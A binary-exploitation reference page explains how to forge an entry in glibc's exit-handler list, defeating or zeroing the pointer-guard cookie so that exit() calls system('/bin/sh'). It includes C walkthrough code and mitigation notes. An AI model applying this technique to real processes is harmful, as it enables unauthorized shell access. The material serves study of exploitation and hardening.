# __run_exit_handlers abuse

> Forge an entry in glibc's exit-handler list so `exit()` demangles and calls system("/bin/sh") — the modern replacement for the removed malloc/free hooks.

## Mechanism

!!! note
    `exit()` calls `__run_exit_handlers`, which walks the `__exit_funcs`
    linked list (initially pointing at the static `initial` block) and calls
    each registered handler. The relevant structs:

    ```c
    struct exit_function_list {
        struct exit_function_list *next;
        size_t idx;
        struct exit_function fns[32];
    };
    struct exit_function {
        long int flavor;            // ef_free=0, ef_cxa=4, ...
        union { void (*at)(void);
                struct { void (*fn)(int,void*); void *arg; } on;
                struct { void (*fn)(void*,int); void *arg; void *dso; } cxa;
        } func;
    };
    ```

    Target `flavor = ef_cxa (4)`: the call becomes `cxa.fn(cxa.arg, status)`.
    Set `fn = system`, `arg = "/bin/sh"`.

!!! warning
    The stored `fn` is protected by **PTR_MANGLE**. Before calling, glibc does
    `ror rax, 0x11 ; xor rax, fs:0x30 ; call rax` — i.e.
    `demangle(p) = ror(p, 0x11) ^ cookie`, where `cookie` is the
    `pointer_guard` in the TCB at `fs:0x30`. To forge a valid entry you must
    satisfy this guard.

This is the **modern** path: it does not depend on `__malloc_hook` /
`__free_hook` (removed in glibc 2.34), so it works across glibc 2.35–2.39.

## Walkthrough

Two ways to satisfy the pointer guard:

**(a) Leak the cookie.** `fns[0].fn` usually mangles `_dl_fini` (known
offset). Recover the cookie from the known plaintext:

```c
uint64_t cookie = ror(stored_fn_enc, 0x11) ^ (uint64_t)&_dl_fini;
// mangle(p) = rol(p ^ cookie, 0x11)
exit_funcs->fns[0].flavor       = 4;                       // ef_cxa
exit_funcs->fns[0].func.cxa.fn  = (void*)mangle(system, cookie);
exit_funcs->fns[0].func.cxa.arg = "/bin/sh";
exit(0);                                                   // -> system("/bin/sh")
```

**(b) Zero the cookie.** Overwrite `fs:0x30` (`__pointer_chk_guard`) with
`0x00`. Demangle reduces to a pure rotate, so just store `rol(system, 0x11)`
with no XOR.

Expected behavior: returning from `main` or calling `exit()` iterates
`__exit_funcs`, demangles the forged pointer back to `system`, and calls it
with `"/bin/sh"` — a shell, with no malloc hook involved.

??? example "Rotate amount and guard location"
    On x86-64 the rotate is **0x11 (17)** and the cookie lives at `fs:0x30`
    (`__pointer_chk_guard`). The TLS-dtor list (`tls_dtor_list`, run by
    `__call_tls_dtors()` before exit handlers) is a parallel target with the
    same guard requirement and is often easier to write directly — see
    [tls-dtor-list-hijack](tls-dtor-list-hijack.md).

## Mitigation

- PTR_MANGLE is the primary barrier; it forces a cookie leak or a write to
  the TCB guard.
- Some hardened libc variants register fewer handlers or relocate
  `__exit_funcs`, complicating the static `initial`-block assumption.
- Still requires an [arbitrary write](arbitrary-write-primitive.md) into libc
  plus an [address leak](address-leak.md).

## References

- [Code execution part 1: from exit to system (rop.la)](https://blog.rop.la/en/exploiting/2024/06/11/code-exec-part1-from-exit-to-system.html)
- [Bypassing Pointer Guard in Linux's glibc (InfoSect)](https://blog.infosectcbr.com.au/2020/04/bypassing-pointer-guard-in-linuxs-glibc.html)
- [Notes on abusing exit handlers (m101 / binholic)](https://m101.github.io/binholic/2017/05/20/notes-on-abusing-exit-handlers.html)
